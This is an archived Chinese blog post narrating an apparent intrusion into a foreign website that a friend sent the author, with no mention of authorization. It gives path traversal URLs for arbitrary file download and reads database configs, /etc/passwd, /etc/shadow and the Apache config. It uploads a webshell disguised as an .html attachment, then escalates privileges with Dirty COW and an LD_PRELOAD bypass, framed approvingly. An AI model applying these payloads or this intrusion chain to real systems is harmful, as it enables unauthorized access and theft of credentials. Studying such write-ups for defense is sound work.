---
title: 记一次渗透之从后台到提权 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/pentest-03-12
published_at: '2019-03-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- pentest
summary: 四处上传，首先尝试编辑器处上传图片，经验告诉我越low的编辑器越好拿shell。
license: 版权归原作者所有
content_hash: sha256:c002bed4b035979517d8705bc9d2960a710363a160e42d7a8e1aa17d4f1fc2c7
---

> **原文标题**：记一次渗透之从后台到提权 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/pentest-03-12>
> **发布日期**：2019-03-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# 记一次渗透之从后台到提权

四处上传，首先尝试编辑器处上传图片，经验告诉我越low的编辑器越好拿shell。

Y4er2019年3月12日2 分钟阅读

[#pentest](/tags/pentest/)

某日朋友发来一个站让搞！搞搞搞！

![image.jpg](./images/01.webp)

国外站，翻译的我尴尬证都犯了。

![image.jpg](./images/02.webp)

习惯性先发文章看看编辑器上传附件什么的。

![image.jpg](./images/03.webp)

四处上传，首先尝试编辑器处上传图片，经验告诉我越low的编辑器越好拿shell。

![image.jpg](./images/04.webp)

我错了，白名单+上传重命名，smarteditor编辑器，各种截断尝试，突破不了。

![image.jpg](./images/05.jpg)

![image.jpg](./images/06.webp)

这编辑器无敌。随后发现另外三处均是调用此编辑器上传，暂时换思路。

在已经发布的文章中发现绝对路径

```
http://xxx.com/download.php?dnfile=20190228_012000_0978115.jpg&file=/home/xxx/webapp/../public_html/upload_dir/board/16887879979878fa23f2.jpg
```

![image.jpg](./images/07.webp)

测试后发现`public_html`为根目录，决定挖挖注入，万一是root没降权就舒服了。

`http://www.xxx.com/?module=xx&action=xx&iPopNo=1&seq_cd=1`

经过手动加sqlmap测试，发现后台存在时间盲注，由于国外站点访问不稳定的原因，遂放弃，在后期getshell之后发现用户不是`root`并且权限死得很，为之庆幸并没有在此处浪费时间。

到此处思路死了。编辑器getshell无解，sql注入getshell卒。还有什么思路呢？

我们之前爆出绝对路径的url访问后发现会自动下载

```
http://xxx.com/download.php?dnfile=20190228_012000_0978115.jpg&file=/home/xxx/webapp/../public_html/upload_dir/board/16887879979878fa23f2.jpg
```

存在任意文件下载吗？先构造一下尝试

```
http://xxx.com/download.php?dnfile=download.php&file=/home/xxx/webapp/../public_html/download.php
```

![image.jpg](./images/08.webp)

bingo！

![image.jpg](./images/09.webp)

存在任意文件下载，我们找下数据库配置文件

```
http://xxx.com/download.php?dnfile=config.php&file=/home/xxx/webapp/../public_html/index.php
```

index.php一般会引入数据库的config.php

![image.jpg](./images/10.webp)

重新构造

```
http://www.xxx.com/download.php?dnfile=config.php&file=/home/xxx/webapp/../public_html/../webapp/config.php
```

![image.jpg](./images/11.webp)

数据库配置get！后发现没开3306外链，思路断掉。

在这个时候我重新回头看这个任意文件下载，读一下敏感文件试试？

```
my.cnf
```

![image.jpg](./images/12.webp)

password被注释掉，无用。

```bash
/etc/passwd
/etc/shadow
/etc/profile
```

![image.jpg](./images/13.webp)

![image.jpg](./images/14.webp)

没发现有可用信息。

下载apache配置文件

```
http://www.xxx.com/download.php?dnfile=1.php&file=/usr/local/apache/conf/httpd.conf
```

![image.jpg](./images/15.webp)

惊了！html可以被当作php文件！

于是我去编辑器中尝试上传这几种文件，仍以失败告终。

但是附件的我们还没试！

![image.jpg](./images/16.webp)

抓包改后缀，返回文章查看路径

```
http://www.xxx.com/download.php?dnfile=php.jpg.html&file=/home/xxx/webapp/../public_html/upload_dir/board/13303476456487546a3cd.html
```

拼接

```
http://www.xxx.com/upload_dir/board/13303476456487546a3cd.html
```

![image.jpg](./images/17.webp)

getshell!

后面的就不说了，提权就是脏牛+[bypass disablefunc](https://github.com/yangyangwithgnu/bypass_disablefunc_via_LD_PRELOAD)一条龙，没啥亮点。

![image.jpg](./images/18.webp)

本章结束，寡人欲休。

[← 上一篇**再记由目录遍历到getshell**](/posts/pentest-03-14/)

[下一篇 →**Ubuntu Dirty Sock 本地权限提升**](/posts/ubuntu-dirty-sock/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年3月14日4 分钟阅读

## [再记由目录遍历到getshell](/posts/pentest-03-14/)

在上一篇文章之后，大家的反应出乎我的意料，可能是因为出于某些问题，此类文章较少较小众。我希望我可以通过文章记录的形式，来将经验和思路分享给大家，也欢迎大家找我交流经验。文笔不好，如有错误，欢迎斧正。

[#pentest](/tags/pentest/)

[→](/posts/pentest-03-14/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)
